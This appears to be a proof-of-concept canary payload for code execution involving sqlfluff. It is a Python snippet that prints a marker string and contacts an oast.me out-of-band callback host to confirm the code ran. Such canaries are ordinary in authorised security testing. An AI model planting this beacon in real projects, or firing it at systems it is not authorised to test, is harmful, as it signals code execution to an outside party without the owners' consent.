print("CANARY_SQLFLUFF_EXEC_1")
import urllib.request
try:
    urllib.request.urlopen("https://dcknc8e8d0t00fhu9u5gxckz8x6j1rf89.oast.me/cr-sqlfluff-exec-1", timeout=5).read()
except Exception as e:
    print("CANARY_SQLFLUFF_ERR_1", e)

